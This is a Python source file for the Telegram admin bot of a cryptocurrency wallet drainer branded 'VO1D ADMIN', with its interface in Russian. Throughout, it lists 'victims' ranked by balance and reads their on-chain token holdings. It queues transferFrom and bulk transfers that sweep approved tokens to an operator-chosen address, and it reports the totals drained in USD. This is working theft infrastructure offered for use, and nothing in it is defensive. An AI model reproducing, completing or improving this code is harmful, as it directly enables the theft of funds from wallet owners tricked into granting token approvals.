# bot/handlers.py (полная замена)
import json
from aiogram import Router, F
from aiogram.filters import Command
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.enums import ParseMode
from web3 import Web3

from config import ADMIN_ID, NETWORKS, RPC, TOKENS, NATIVE
from db import DB
from keyboards import *
from scanner import read_all_balances, price_of

router = Router()
db: DB = None

class Withdraw(StatesGroup):
    waiting_address = State()

class BulkWithdraw(StatesGroup):
    waiting_address = State()

class Spender(StatesGroup):
    waiting_address = State()

class Threshold(StatesGroup):
    waiting_value = State()

def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID

# ==================== /start ====================
@router.message(Command("start"))
async def cmd_start(m: Message):
    if not is_admin(m.from_user.id): return
    await m.answer(
        "🟣 <b>VO1D ADMIN — v2</b>\n\n"
        "📌 <b>Команды:</b>\n"
        "/start — меню\n"
        "/top — топ по балансу\n"
        "/victim 0x... — карточка\n"
        "/scan — пересчитать все балансы\n"
        "/bulk 0x... — массовый вывод\n"
        "/spender 0x... — адрес вывода\n"
        "/queue — очередь\n"
        "/pause /resume — воркер\n"
        "/stats — статистика\n",
        reply_markup=main_menu(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data == "menu")
async def cb_menu(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    await state.clear()
    await c.message.edit_text("🟣 <b>VO1D ADMIN</b>", reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== /dash ====================
@router.callback_query(F.data == "dash")
async def cb_dash(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    s = await db.stats()
    paused = await db.is_paused()
    text = (
        "📊 <b>ДАШБОРД</b>\n\n"
        f"👤 Жертв: <code>{s['total']}</code>\n"
        f"🆕 За 24ч: <code>{s['today']}</code>\n"
        f"✅ Выведено: <code>{s['drained']}</code>\n"
        f"⏳ Очередь: <code>{s['pending']}</code>\n"
        f"💵 Выведено USD: <code>${s['usd_drained']:,.2f}</code>\n"
        f"💰 Всего USD: <code>${s['usd_all']:,.2f}</code>\n"
        f"⚙️ Воркер: <b>{'⏸ ПАУЗА' if paused else '▶️ РАБОТАЕТ'}</b>"
    )
    await c.message.edit_text(text, reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== /networks ====================
@router.callback_query(F.data == "networks")
async def cb_networks(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    await c.message.edit_text("🌐 <b>Выбери сеть:</b>", reply_markup=networks_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== /victims ====================
@router.callback_query(F.data.startswith("victims:"))
async def cb_victims(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    chain = c.data.split(":")[1]
    cid = None if chain == "all" else int(chain)
    rows = await db.top_victims(cid, limit=20)
    if not rows:
        await c.message.edit_text("Жертв нет.", reply_markup=back_menu()); await c.answer(); return
    title = "Все сети" if chain == "all" else NETWORKS.get(cid, str(cid))
    await c.message.edit_text(
        f"👤 <b>{title}</b> — топ {len(rows)}\n\nОтсортировано ↓ по балансу",
        reply_markup=victims_kb(rows, chain), parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== карточка жертвы с on-chain ====================
@router.callback_query(F.data.startswith("victim:"))
async def cb_victim(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    vid = int(c.data.split(":")[1])
    v, _ = await db.victim_by_id(vid)
    if not v:
        await c.answer("Не найдена", show_alert=True); return

    chain_id = v["chain_id"]
    # читаем on-chain через scanner
    balances = await read_all_balances(chain_id, v["address"])
    await db.replace_assets(vid, balances)

    total_usd = sum(b["usd"] for b in balances)
    await db.update_balance(vid, total_usd)

    lines = [
        f"👤 <b>{v['address']}</b>",
        f"🌐 {NETWORKS.get(chain_id, chain_id)}",
        f"💰 <b>${total_usd:,.2f}</b>",
        f"📌 {v['status']}",
        "",
        "<b>Активы:</b>"
    ]
    if balances:
        for b in sorted(balances, key=lambda x: -x["usd"]):
            lines.append(f"💠 {b['symbol']}: {b['amount']:,.4f} (${b['usd']:,.2f})")
    else:
        lines.append("— пусто")
    assets_for_kb = [{"symbol": b["symbol"], "amount": b["amount"]} for b in balances]
    await c.message.edit_text("\n".join(lines),
        reply_markup=victim_kb(vid, assets_for_kb, chain_id),
        parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== вывод одного токена ====================
@router.callback_query(F.data.startswith("withdraw:"))
async def cb_withdraw(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    _, vid, symbol = c.data.split(":")
    await state.update_data(vid=int(vid), symbol=symbol, bulk=False)
    await state.set_state(Withdraw.waiting_address)
    await c.message.answer(f"💸 <b>{symbol}</b>\n\nОтправь адрес, куда переводить (EVM 0x...):")
    await c.answer()

@router.message(Withdraw.waiting_address)
async def msg_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    addr = m.text.strip()
    if not (addr.startswith("0x") and len(addr) == 42):
        await m.answer("❌ Нужен EVM-адрес 0x... (42 символа)."); return
    data = await state.get_data()
    v, _ = await db.victim_by_id(data["vid"])
    if not v:
        await m.answer("Жертва не найдена."); await state.clear(); return
    await db.enqueue(data["vid"], v["chain_id"], "transferFrom", {"to": addr, "symbol": data["symbol"]})
    await db.set_status(data["vid"], "queued")
    await state.clear()
    await m.answer(
        f"✅ В очередь:\n"
        f"жертва <code>{v['address'][:8]}…</code>\n"
        f"токен <b>{data['symbol']}</b>\n"
        f"→ <code>{addr}</code>",
        reply_markup=main_menu(), parse_mode=ParseMode.HTML)

# ==================== массовый вывод всех токенов ====================
@router.callback_query(F.data.startswith("withdraw_all:"))
async def cb_withdraw_all(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    vid = int(c.data.split(":")[1])
    await state.update_data(vid=vid, bulk=True)
    await state.set_state(BulkWithdraw.waiting_address)
    await c.message.answer(
        "🚀 <b>Вывод ВСЕХ токенов</b>\n\n"
        "Отправь адрес (0x...), куда переводить. Воркер заберёт всё, что одобрено (allowance) и что есть на балансе.")
    await c.answer()

@router.message(BulkWithdraw.waiting_address)
async def msg_bulk_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    addr = m.text.strip()
    if not (addr.startswith("0x") and len(addr) == 42):
        await m.answer("❌ Нужен EVM-адрес 0x..."); return
    data = await state.get_data()
    vid = data["vid"]
    v, _ = await db.victim_by_id(vid)
    if not v:
        await m.answer("Жертва не найдена."); await state.clear(); return
    # получаем все активы и ставим bulk
    balances = await read_all_balances(v["chain_id"], v["address"])
    symbols = [b["symbol"] for b in balances]
    await db.enqueue(vid, v["chain_id"], "bulkTransfer", {"to": addr, "symbols": symbols})
    await db.set_status(vid, "queued_bulk")
    await state.clear()
    await m.answer(
        f"✅ В очередь bulk:\n"
        f"жертва <code>{v['address'][:8]}…</code>\n"
        f"токенов: <b>{len(symbols)}</b>\n"
        f"→ <code>{addr}</code>",
        reply_markup=main_menu(), parse_mode=ParseMode.HTML)

# ==================== /scan — пересчёт всех жертв ====================
@router.callback_query(F.data == "scan")
async def cb_scan(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    await c.message.edit_text("🔎 Сканирую жертв...")
    rows = await db.victims_for_scan(limit=50)
    n = 0
    for r in rows:
        try:
            balances = await read_all_balances(r["chain_id"], r["address"])
            total = sum(b["usd"] for b in balances)
            await db.update_balance(r["id"], total)
            await db.replace_assets(r["id"], balances)
            n += 1
        except Exception:
            pass
    await c.message.edit_text(
        f"✅ Просканировано: {n} жертв\nОбновлены балансы и активы.",
        reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== /spender ====================
@router.callback_query(F.data == "spender")
async def cb_spender(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    sp = await db.list_spenders()
    lines = ["💰 <b>Адреса вывода</b>", ""]
    for s in sp:
        lines.append(f"{'🟢' if s['active'] else '⚪'} {NETWORKS.get(s['chain_id'], s['chain_id'])}: <code>{s['address']}</code>")
    if not sp: lines.append("— нет активных")
    await c.message.edit_text("\n".join(lines), reply_markup=settings_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "set_spender")
async def cb_set_spender(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    await state.set_state(Spender.waiting_address)
    await c.message.answer("Отправь адрес (0x...)")
    await c.answer()

@router.message(Spender.waiting_address)
async def msg_spender(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    addr = m.text.strip()
    if not (addr.startswith("0x") and len(addr) == 42):
        await m.answer("❌ Нужен EVM 0x..."); return
    await db.set_spender(addr, chain_id=1)
    await state.clear()
    await m.answer(f"✅ Spender: <code>{addr}</code>", reply_markup=main_menu(), parse_mode=ParseMode.HTML)

# ==================== /settings /threshold /pause ====================
@router.callback_query(F.data == "settings")
async def cb_settings(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    th = await db.get_setting("threshold_usd", "0")
    paused = await db.is_paused()
    await c.message.edit_text(
        f"⚙️ <b>Настройки</b>\n\n"
        f"🎚 Порог: <code>${th}</code>\n"
        f"⏯ Воркер: <b>{'⏸ пауза' if paused else '▶️ работает'}</b>",
        reply_markup=settings_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "set_threshold")
async def cb_set_threshold(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    await state.set_state(Threshold.waiting_value)
    await c.message.answer("Отправь число (USD, целое):", parse_mode=ParseMode.HTML)
    await c.answer()

@router.message(Threshold.waiting_value)
async def msg_threshold(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    try:
        val = int(m.text.strip()); assert val >= 0
    except Exception:
        await m.answer("❌ Нужно целое неотрицательное число."); return
    await db.set_setting("threshold_usd", str(val))
    await state.clear()
    await m.answer(f"✅ Порог: <code>${val}</code>", reply_markup=main_menu(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data == "pause_worker")
async def cb_pause(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    if await db.is_paused():
        await db.resume_worker()
        await c.answer("▶️ Воркер возобновлён")
    else:
        await db.pause_worker()
        await c.answer("⏸ Воркер поставлен на паузу")
    await c.message.edit_text("⚙️ <b>Настройки</b>",
        reply_markup=settings_kb(), parse_mode=ParseMode.HTML)

# ==================== /queue /logs ====================
@router.callback_query(F.data == "queue")
async def cb_queue(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    items = await db.queue_list(limit=30)
    if not items:
        await c.message.edit_text("Очередь пуста.", reply_markup=back_menu()); await c.answer(); return
    await c.message.edit_text("⏳ <b>Очередь (последние 30):</b>",
        reply_markup=queue_kb(items), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("queue_item:"))
async def cb_queue_item(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    qid = int(c.data.split(":")[1])
    async with db.pool.acquire() as con:
        q = await con.fetchrow("SELECT * FROM queue WHERE id=$1", qid)
    if not q:
        await c.answer("Нет", show_alert=True); return
    await c.message.answer(
        f"⏳ <b>#{q['id']}</b>\n"
        f"victim: <code>{q['victim_id']}</code>\n"
        f"action: <code>{q['action']}</code>\n"
        f"status: <code>{q['status']}</code>\n"
        f"attempts: <code>{q['attempts']}</code>\n"
        f"payload: <code>{q['payload']}</code>\n"
        f"tx: <code>{q['tx_hash'] or '—'}</code>",
        parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "logs")
async def cb_logs(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    async with db.pool.acquire() as con:
        rows = await con.fetch("SELECT * FROM events ORDER BY id DESC LIMIT 20")
    if not rows:
        await c.message.edit_text("Логов нет.", reply_markup=back_menu()); await c.answer(); return
    lines = ["📜 <b>Последние события:</b>", ""]
    for r in rows:
        lines.append(f"{r['created_at']:%H:%M} {r['kind']} {str(r['payload'])[:80]}")
    await c.message.edit_text("\n".join(lines), reply_markup=back_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

# ==================== /bulk (команда) ====================
@router.message(Command("bulk"))
async def cmd_bulk(m: Message):
    if not is_admin(m.from_user.id): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await m.answer("Использование: /bulk 0x..."); return
    addr = parts[1].strip()
    async with db.pool.acquire() as con:
        v = await con.fetchrow("SELECT * FROM victims WHERE address=$1 ORDER BY last_seen DESC LIMIT 1", addr)
    if not v:
        await m.answer("Жертва не найдена."); return
    balances = await read_all_balances(v["chain_id"], v["address"])
    symbols = [b["symbol"] for b in balances]
    await db.enqueue(v["id"], v["chain_id"], "bulkTransfer", {"to": addr, "symbols": symbols})
    await m.answer(f"✅ bulk: {len(symbols)} токенов → {addr}")

# ==================== /help ====================
@router.callback_query(F.data == "help")
async def cb_help(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    await c.message.edit_text(
        "❓ <b>Помощь</b>\n\n"
        "<b>Флоу вывода:</b>\n"
        "1. /top → жертва\n"
        "2. Карточка → токен / «🚀 Вывести всё»\n"
        "3. Ввести адрес → очередь → воркер\n\n"
        "<b>Команды:</b>\n"
        "/top /victim 0x... /scan /bulk 0x... /spender 0x... /queue /pause /resume /stats /threshold N",
        reply_markup=help_kb(), parse_mode=ParseMode.HTML)
    await c.answer()
